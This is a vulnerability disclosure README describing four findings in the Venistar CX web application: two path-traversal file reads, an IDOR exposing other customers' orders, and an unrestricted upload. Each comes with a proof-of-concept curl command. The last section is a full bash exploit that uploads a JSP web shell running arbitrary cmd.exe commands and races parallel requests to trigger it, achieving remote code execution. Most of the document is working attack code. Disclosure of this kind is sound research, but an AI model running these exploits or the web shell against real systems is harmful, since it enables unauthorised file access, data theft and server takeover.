# Venistar CX security findings

This repository summarizes four findings submitted for CVE assignment. The references below are the request identifiers recorded in the research notes; they are **not assigned CVE IDs**. Replace them with the official identifiers when available.

| Finding | Weakness | CAN | Researcher CVSS 3.1 assessment |
| --- | --- | --- | --- |
| Local File Inclusion (LFI) - getResource | CWE-22 | CAN-2026-2030725 | 7.5 (High) |
| Local File Inclusion (LFI) - file | CWE-22 | CAN-2026-2031991 | 8.6 (High) |
| Insecure Direct Object Reference (IDOR) | CWE-639 | CAN-2026-2030726 | 6.5 (Medium) |
| Unrestricted File Upload leading to Remote Code Execution | CWE-434 | CAN-2026-2031992 | 9.9 (Critical) |

## Local File Inclusion (LFI) - getResource

TA Local File Inclusion (LFI) vulnerability in the `/ACX/getResource` endpoint of Venistar CX allows unauthenticated remote attackers to read arbitrary files and enumerate directory contents within the web application root via a crafted HTTP request.

**Severity assessment:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`.

**PoC:**

```bash
curl -sk https://$TARGET/ACX/getResource?resource=/
```

![Listing directory content](assets/LFI-getResource.png)
![Listing directory content](assets/LFI-getResource2.png)
![Listing files content](assets/LFI-getResource3.png)

## Local File Inclusion (LFI) - file

A Local File Inclusion (LFI) vulnerability in the `/ACX/file/x` endpoint of Venistar CX allows unauthenticated remote attackers to read arbitrary files from the underlying operating system via a crafted HTTP request.

**Severity assessment:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N`.

**PoC:**

```bash
curl -sk "https://$TARGET/ACX/file/x?fileName=C:/Windows/System32/drivers/etc/hosts"
```

![Reading Windows Hosts File](assets/LFI-file.png)

## Insecure Direct Object Reference (IDOR)

An Insecure Direct Object Reference (IDOR) vulnerability in the `/ACX/rest_api/orders/` endpoint of Venistar CX allows authenticated remote attackers to access order details belonging to arbitrary users via a crafted HTTP request.

**Severity assessment:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`.

**PoC:**

```bash
curl -sk "https://$TARGET/ACX/rest_api/orders/$ORDERNUMBER?viewType=CUSTOMER&pageId=orders&componentId=detail" -H 'X-Far-Authentication: {"host":"$IP", "sessionID":"$TOKEN","contextPath":""}'
```

![Reading Customer-1 order data](assets/IDOR1.png)
![Reading Customer-2 order data](assets/IDOR2.png)
![Reading Customer-3 order data](assets/IDOR3.png)

## File upload validation

An unrestricted file upload vulnerability in the `/ACX/uploadHtml` endpoint of Venistar CX allows authenticated remote attackers to upload arbitrary file types, potentially leading to remote code execution, via a crafted HTTP request.

**Severity assessment:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H`.

**PoC:**

```bash
#!/usr/bin/env bash

# ─── Argument parsing ─────────────────────────────────────────────────────────
TARGET=""
COOKIE=""
ACX_PATH="/ACX"
COMMAND="whoami"

while [[ $# -gt 0 ]]; do
    case "$1" in
        --target)
            TARGET="$2"; shift 2 ;;
        --cookie)
            COOKIE="$2"; shift 2 ;;
        --acx-path)
            ACX_PATH="$2"; shift 2 ;;
        --command|-c)
            COMMAND="$2"; shift 2 ;;
        *)
            echo "Usage: $0 --target <domain> --cookie <JSESSIONID_value> [--acx-path <path>] [-c|--command <cmd>]"
            exit 1 ;;
    esac
done

if [[ -z "$TARGET" || -z "$COOKIE" ]]; then
    echo "[-] Both --target and --cookie are required."
    echo "    Usage: $0 --target example.com --cookie AABBCCDD11223344FAKETOKEN00000000 [--acx-path /ACX] [-c 'whoami']"
    exit 1
fi

# Escape command for embedding in a Java double-quoted string literal
COMMAND_ESCAPED=${COMMAND//\\/\\\\}
COMMAND_ESCAPED=${COMMAND_ESCAPED//\"/\\\"}

# Strip trailing slash, ensure leading slash
ACX_PATH="/${ACX_PATH#/}"
ACX_PATH="${ACX_PATH%/}"

# ─── Derived URLs (cookie value is embedded in the LFI path) ──────────────────
UPLOAD_URL="https://${TARGET}${ACX_PATH}/uploadHtml"
LFI_URL="https://${TARGET}${ACX_PATH}/${COOKIE}/rce.jsp"

# ─── Tunables ─────────────────────────────────────────────────────────────────
UPLOAD_WORKERS=5
LFI_WORKERS=20
TIMEOUT=2

echo "[*] Starting race condition attack"
echo "[*] Target  -> $TARGET"
echo "[*] ACX     -> $ACX_PATH"
echo "[*] Command -> cmd.exe /c $COMMAND"
echo "[*] Upload  -> $UPLOAD_URL  (workers: $UPLOAD_WORKERS)"
echo "[*] Trigger -> $LFI_URL     (workers: $LFI_WORKERS)"
echo ""

upload_worker() {
    while [ ! -f /tmp/lfi.done ]; do
        curl --path-as-is -s -k -X POST \
            -H "Host: ${TARGET}" \
            -H 'Cache-Control: max-age=0' \
            -H 'Sec-Ch-Ua: "Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"' \
            -H 'Sec-Ch-Ua-Mobile: ?0' \
            -H 'Sec-Ch-Ua-Platform: "Windows"' \
            -H 'Upgrade-Insecure-Requests: 1' \
            -H 'Content-Type: multipart/form-data; boundary=----WebKitFormBoundarykk9hZ8JD1KdGsIbV' \
            -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36' \
            -H "Origin: https://${TARGET}" \
            -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
            -H 'Sec-Fetch-Site: same-origin' \
            -H 'Sec-Fetch-Mode: navigate' \
            -H 'Sec-Fetch-User: ?1' \
            -H 'Sec-Fetch-Dest: iframe' \
            -H 'Accept-Encoding: gzip, deflate, br' \
            -H 'Accept-Language: en-IT,en-GB;q=0.9,en-US;q=0.8,en;q=0.7' \
            -H 'Priority: u=0, i' \
            -H 'Connection: keep-alive' \
            -b "JSESSIONID=${COOKIE}; bconn=acquired; sidebar_closed=0" \
            --data-binary $'------WebKitFormBoundarykk9hZ8JD1KdGsIbV\x0d\x0aContent-Disposition: form-data; name="ice.component"\x0d\x0a\x0d\x0afileTransferForm:inputFileComponent\x0d\x0a------WebKitFormBoundarykk9hZ8JD1KdGsIbV\x0d\x0aContent-Disposition: form-data; name="ice.view"\x0d\x0a\x0d\x0a1\x0d\x0a------WebKitFormBoundarykk9hZ8JD1KdGsIbV\x0d\x0aContent-Disposition: form-data; name="upload"; filename="rce.jsp"\x0d\x0aContent-Type: application/octet-stream\x0d\x0a\x0d\x0a<%@ page import="java.io.*" %>\x0d\x0a<%\x0d\x0a    String command = "cmd.exe /c '"${COMMAND_ESCAPED}"$'";\x0d\x0a    Process process = Runtime.getRuntime().exec(command);\x0d\x0a    BufferedReader reader = new BufferedReader(\x0d\x0a        new InputStreamReader(process.getInputStream())\x0d\x0a    );\x0d\x0a    StringBuilder output = new StringBuilder();\x0d\x0a    String line;\x0d\x0a    while ((line = reader.readLine()) != null) {\x0d\x0a        output.append(line).append("\\n");\x0d\x0a    }\x0d\x0a    reader.close();\x0d\x0a    process.waitFor();\x0d\x0a%>\x0d\x0a<pre><%= output.toString() %></pre>\x0d\x0a------WebKitFormBoundarykk9hZ8JD1KdGsIbV--\x0d\x0a' \
            --max-time "$TIMEOUT" \
            "$UPLOAD_URL" -o /dev/null

        echo "[$(date '+%H:%M:%S')] [UPLOAD] worker $1 fired"
    done
}

lfi_worker() {
    while [ ! -f /tmp/lfi.done ]; do
        RESPONSE=$(curl --path-as-is -sk --max-time "$TIMEOUT" -w "\n%{http_code}" "$LFI_URL")
        STATUS=$(echo "$RESPONSE" | tail -1)
        BODY=$(echo "$RESPONSE" | head -n -1)

        if [ "$STATUS" -eq 200 ] && [ -n "$BODY" ]; then
            if ( set -C; echo "$$" > /tmp/lfi.done ) 2>/dev/null; then
                echo ""
                echo "[+] [$(date '+%H:%M:%S')] GOT 200 OK — JSP executed!"
                echo ""
                echo "=== RESPONSE BODY ==="
                echo "$BODY"
                echo "====================="
            fi
            break
        fi
    done
}

trap 'rm -f /tmp/lfi.done; echo ""; echo "[*] Stopped."; exit' INT TERM

rm -f /tmp/lfi.done

echo "[*] Spawning $UPLOAD_WORKERS upload workers..."
for i in $(seq 1 $UPLOAD_WORKERS); do
    upload_worker "$i" &
done

echo "[*] Spawning $LFI_WORKERS LFI workers..."
for i in $(seq 1 $LFI_WORKERS); do
    lfi_worker &
done

echo "[*] All workers running. Waiting for hit..."
echo ""

wait
rm -f /tmp/lfi.done
```

![Listing Temporary Upload Directories](assets/FileUpload1.png)
![Uploading a file](assets/FileUpload2.png)
![Executing PoC script to achieve Remote Code Execution](assets/FileUpload3.png)
